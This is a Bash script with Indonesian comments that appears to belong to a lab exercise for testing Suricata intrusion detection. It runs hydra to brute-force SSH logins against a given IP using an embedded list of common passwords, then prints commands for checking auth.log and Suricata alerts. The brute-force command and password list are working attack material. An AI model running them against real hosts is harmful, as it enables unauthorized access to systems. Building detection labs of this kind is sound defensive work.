#!/bin/bash
# bruteforce.sh - Tahap 2: Brute Force SSH menggunakan hydra
# Jalankan dari Arch Linux: ./bruteforce.sh <TARGET_IP>
# Install: sudo pacman -S hydra
#
# PENTING: hanya jalankan ke infrastruktur lab milik sendiri.

if [ -z "$1" ]; then
  echo "Penggunaan: ./bruteforce.sh <TARGET_IP>"
  echo "Contoh   : ./bruteforce.sh 54.123.45.67"
  exit 1
fi

TARGET=$1
TIMESTAMP=$(date +%Y%m%d_%H%M%S)
OUTDIR="../docs/screenshots"
mkdir -p "$OUTDIR"
WORDLIST="./wordlist_small.txt"

# Buat wordlist kecil yang cukup untuk trigger deteksi Suricata
# (tidak perlu berhasil -- tujuannya memicu alert, bukan crack password)
cat > "$WORDLIST" << 'WORDS'
password
123456
admin
ubuntu
toor
letmein
qwerty
root
test
guest
dvwapassword123
changeme
password123
P@ssw0rd
WORDS

echo "========================================"
echo " PHASE 2: SSH BRUTE FORCE SIMULATION"
echo " Target  : $TARGET"
echo " Wordlist: $WORDLIST ($(wc -l < "$WORDLIST") kata)"
echo " Tujuan  : trigger alert Suricata, BUKAN crack password"
echo " Waktu   : $(date)"
echo "========================================"

echo ""
echo "[*] Memulai hydra..."
echo "[*] Biarkan sampai selesai (wordlist kecil, cepat selesai)"
echo ""

# -t 4 = 4 thread paralel (cukup untuk trigger threshold Suricata)
# -f   = stop saat password pertama ditemukan (kalau ada)
# -V   = verbose, tampilkan tiap percobaan (bagus untuk screenshot)
hydra -l ubuntu -P "$WORDLIST" -t 4 -f -V "ssh://$TARGET" \
  2>&1 | tee "${OUTDIR}/bruteforce_${TIMESTAMP}.txt"

echo ""
echo "========================================"
echo " Brute force selesai."
echo " Hasil disimpan di: ${OUTDIR}/bruteforce_${TIMESTAMP}.txt"
echo ""
echo " Verifikasi deteksi di EC2:"
echo "   sudo grep 'Failed password' /var/log/auth.log | tail -20"
echo "   sudo tail /var/log/suricata/eve.json | jq 'select(.event_type==\"alert\")'"
echo "========================================"
